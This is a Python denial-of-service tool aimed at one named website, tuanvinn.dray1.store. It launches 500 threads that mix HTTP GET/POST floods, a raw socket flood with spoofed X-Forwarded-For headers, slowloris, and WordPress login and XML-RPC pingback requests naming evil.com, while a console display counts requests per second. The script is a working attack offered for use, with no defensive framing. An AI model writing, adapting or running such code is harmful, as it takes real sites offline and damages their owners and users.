import socket
import threading
import random
import time
import ssl
import urllib.request
import urllib.error
import json
import os

os.system('clear')
print("""
█▀▀ █▀▀ █▀▀   █▀█ ▄▀█ █▀▀ █▀▀ █▀█
█▄█ ██▄ █▄█   █▀▄ █▀█ █▄▄ ██▄ █▀▄
Target: https://tuanvinn.dray1.store
""")

# Target details
TARGET_DOMAIN = "tuanvinn.dray1.store"
TARGET_IP = socket.gethostbyname(TARGET_DOMAIN)
PORTS = [80, 443, 8080, 8443]
req_count = 0
active_threads = 0

# Generate fake user agents
USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:109.0) Gecko/20100101 Firefox/121.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36 Edg/120.0.0.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_2 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Mobile/15E148 Safari/604.1"
]

# Attack vectors
def http_flood():
    global req_count, active_threads
    active_threads += 1
    while True:
        try:
            # Randomize endpoints
            endpoints = [
                "/", "/index.html", "/wp-login.php", "/admin", "/api/v1/users",
                "/products", "/cart", "/checkout", "/wp-admin", "/config.xml",
                "/.env", "/phpinfo.php", "/api", "/graphql"
            ]
            
            endpoint = random.choice(endpoints)
            url = f"https://{TARGET_DOMAIN}{endpoint}?cache={random.randint(1,999999)}"
            
            # Create request with random headers
            headers = {
                'User-Agent': random.choice(USER_AGENTS),
                'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
                'Accept-Language': 'en-US,en;q=0.5',
                'Accept-Encoding': 'gzip, deflate, br',
                'Connection': 'keep-alive',
                'Upgrade-Insecure-Requests': '1',
                'Cache-Control': 'no-cache',
                'Pragma': 'no-cache'
            }
            
            # HTTPS request
            req = urllib.request.Request(url, headers=headers)
            context = ssl._create_unverified_context()
            
            with urllib.request.urlopen(req, context=context, timeout=5) as response:
                pass
                
            req_count += 1
            
            # POST request with junk data
            if random.random() > 0.7:
                post_url = f"https://{TARGET_DOMAIN}/wp-json/wp/v2/posts"
                data = json.dumps({"title": "x"*500, "content": "y"*5000}).encode()
                post_req = urllib.request.Request(post_url, data=data, headers={
                    'User-Agent': random.choice(USER_AGENTS),
                    'Content-Type': 'application/json'
                })
                urllib.request.urlopen(post_req, context=context, timeout=3)
                req_count += 1
                
        except Exception as e:
            continue

def socket_flood():
    global req_count, active_threads
    active_threads += 1
    while True:
        try:
            # TCP socket flood
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(2)
            s.connect((TARGET_IP, random.choice(PORTS)))
            
            # HTTP request via socket
            request = f"GET /?{random.randint(1,999999)} HTTP/1.1\r\n"
            request += f"Host: {TARGET_DOMAIN}\r\n"
            request += f"User-Agent: {random.choice(USER_AGENTS)}\r\n"
            request += f"Accept: */*\r\n"
            request += f"Connection: keep-alive\r\n"
            request += f"X-Forwarded-For: {random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}\r\n"
            request += "\r\n"
            
            for _ in range(random.randint(1, 10)):
                s.send(request.encode())
                req_count += 1
            
            s.close()
            
        except:
            try:
                s.close()
            except:
                pass
            continue

def slowloris():
    global req_count, active_threads
    active_threads += 1
    while True:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(10)
            s.connect((TARGET_IP, 443))
            
            # Initial request
            s.send(f"GET /?{random.randint(1,9999)} HTTP/1.1\r\n".encode())
            s.send(f"Host: {TARGET_DOMAIN}\r\n".encode())
            s.send("User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)\r\n".encode())
            s.send("Content-Length: 1000000\r\n".encode())
            
            # Keep connection alive with partial headers
            while True:
                s.send(f"X-{random.randint(1,9999)}: {random.randint(1,9999)}\r\n".encode())
                time.sleep(random.uniform(5, 30))
                req_count += 1
                
        except:
            continue

def wordpress_specific():
    global req_count, active_threads
    active_threads += 1
    wp_endpoints = [
        "/wp-login.php", "/wp-admin/admin-ajax.php", "/xmlrpc.php",
        "/wp-json/wp/v2/posts", "/wp-json/wc/v3/products",
        "/wp-admin/install.php", "/wp-includes/rss-functions.php"
    ]
    
    while True:
        try:
            endpoint = random.choice(wp_endpoints)
            url = f"https://{TARGET_DOMAIN}{endpoint}"
            
            headers = {
                'User-Agent': random.choice(USER_AGENTS),
                'Content-Type': 'application/x-www-form-urlencoded'
            }
            
            # WP login attempts
            if "wp-login.php" in endpoint:
                data = urllib.parse.urlencode({
                    'log': 'admin',
                    'pwd': 'x'*100,
                    'wp-submit': 'Log In',
                    'redirect_to': f'https://{TARGET_DOMAIN}/wp-admin/',
                    'testcookie': '1'
                }).encode()
                
                req = urllib.request.Request(url, data=data, headers=headers)
                context = ssl._create_unverified_context()
                urllib.request.urlopen(req, context=context, timeout=3)
                req_count += 2
                
            # XML-RPC attack
            elif "xmlrpc.php" in endpoint:
                xml_data = """<?xml version="1.0"?>
                <methodCall>
                <methodName>pingback.ping</methodName>
                <params>
                <param><value><string>http://evil.com/</string></value></param>
                <param><value><string>https://%s/</string></value></param>
                </params>
                </methodCall>""" % TARGET_DOMAIN
                
                req = urllib.request.Request(url, data=xml_data.encode(), headers={
                    'User-Agent': random.choice(USER_AGENTS),
                    'Content-Type': 'text/xml'
                })
                urllib.request.urlopen(req, timeout=2)
                req_count += 1
                
        except:
            continue

# Main attack
def start_attack(thread_count=500):
    print(f"[+] Target IP: {TARGET_IP}")
    print(f"[+] Starting {thread_count} threads...")
    print("[+] Press Ctrl+C to stop\n")
    
    threads = []
    attack_methods = [http_flood, socket_flood, slowloris, wordpress_specific]
    
    for i in range(thread_count):
        method = random.choice(attack_methods)
        t = threading.Thread(target=method)
        t.daemon = True
        t.start()
        threads.append(t)
        
        if i % 50 == 0:
            print(f"[+] Thread {i} started")
    
    # Monitor
    start_time = time.time()
    try:
        while True:
            time.sleep(1)
            elapsed = time.time() - start_time
            os.system('clear')
            print(f"""
█▀▀ █▀▀ █▀▀   █▀█ ▄▀█ █▀▀ █▀▀ █▀█
█▄█ ██▄ █▄█   █▀▄ █▀█ █▄▄ ██▄ █▀▄

Target: https://{TARGET_DOMAIN}
IP: {TARGET_IP}
Time: {int(elapsed)}s
Requests: {req_count}
RPS: {int(req_count/elapsed) if elapsed>0 else 0}
Active Threads: {active_threads}
            """)
            print("[+] ATTACKING... Press Ctrl+C to STOP")
            
    except KeyboardInterrupt:
        print(f"\n[!] Stopped")
        print(f"[+] Total requests: {req_count}")
        print(f"[+] Total time: {int(elapsed)}s")
        print(f"[+] Average RPS: {int(req_count/elapsed) if elapsed>0 else 0}")

if __name__ == "__main__":
    # Install dependencies jika perlu
    try:
        import ssl
        import urllib.request
    except:
        os.system("pip install urllib3")
    
    start_attack(500)  # 500 threads
